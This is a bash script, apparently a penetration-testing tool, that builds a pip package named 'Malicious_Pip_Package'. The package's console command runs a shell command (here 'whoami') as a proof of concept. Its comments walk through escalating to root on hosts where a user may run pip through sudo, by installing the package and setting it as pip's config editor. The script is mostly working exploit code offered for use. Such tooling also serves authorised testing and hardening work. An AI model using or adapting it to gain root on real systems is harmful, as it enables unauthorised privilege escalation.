#!/bin/bash
# Malicious Pip Package Builder v1.0.0   by 0bfxgh0st*
# good for those cases where you can exec pip as sudo for privesc.
#
# This script will create and build a simple pip project that contains the following:
#
# $ tree /tmp/package_build/
# /tmp/package_build/
# ├── code_0000.py
# └── pyproject.toml
#
# After building packages:
#
# $ tree /tmp/package_build/
# /tmp/package_build/
# ├── code_0000.py
# ├── dist
# │   ├── malicious_pip_package-1.0.0-py3-none-any.whl
# │   └── malicious_pip_package-1.0.0.tar.gz
# └── pyproject.toml
# 
# Copy the packages to the machine where you will install
# Execute pip install malicious_pip_package-1.0.0.tar.gz
# (Depends of the kernel you are using you will need to use python virtual env (venv))
# Once installed, it will generate a script in /usr/local/bin/c0de
# Type c0de command, that will be the trigger that will execute code in code_0000.py function
#
# For PrivEsc hint: if user can execute for example sudo /usr/bin/pip you can do the following:
# sudo /usr/bin/pip install malicious_pip_package-1.0.0.tar.gz
# sudo /usr/bin/pip config --editor '/usr/local/bin/c0de' edit

if [ -z "$1" ]; then
	echo "Usage bash "$0" WORKING_DIR [--install]"
	echo Example bash "$0" /tmp
	exit
fi
if [ "$2" == "--install" ]; then
	install=true
fi
working_dir="$1/package_build"
mkdir -p "$working_dir"
cat << "EOF" > "$working_dir/code_0000.py"
import os
def main():
	print("code_0000 executed")
	os.system("whoami")
if __name__ == "__main__":
	main()
EOF
echo "$working_dir/code_0000.py file generated."
cat << "EOF" > "$working_dir/pyproject.toml"
[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"

[project]
name = "Malicious_Pip_Package"
version = "1.0.0"

[project.scripts]
c0de = "code_0000:main"

[tool.setuptools]
py-modules = ["code_0000"]
EOF
echo "$working_dir/pyproject.toml file generated."
echo Setting virtual env
python3 -m venv "$working_dir/.venv"
source "$working_dir/.venv/bin/activate"
if [ "$install" == true ]; then
	echo Installing
	pip install -e "$working_dir"
else
	"$working_dir/.venv/bin/pip" install build
	"$working_dir/.venv/bin/python" -m build "$working_dir"
fi
echo type source "$working_dir/.venv/bin/activate" and write c0de
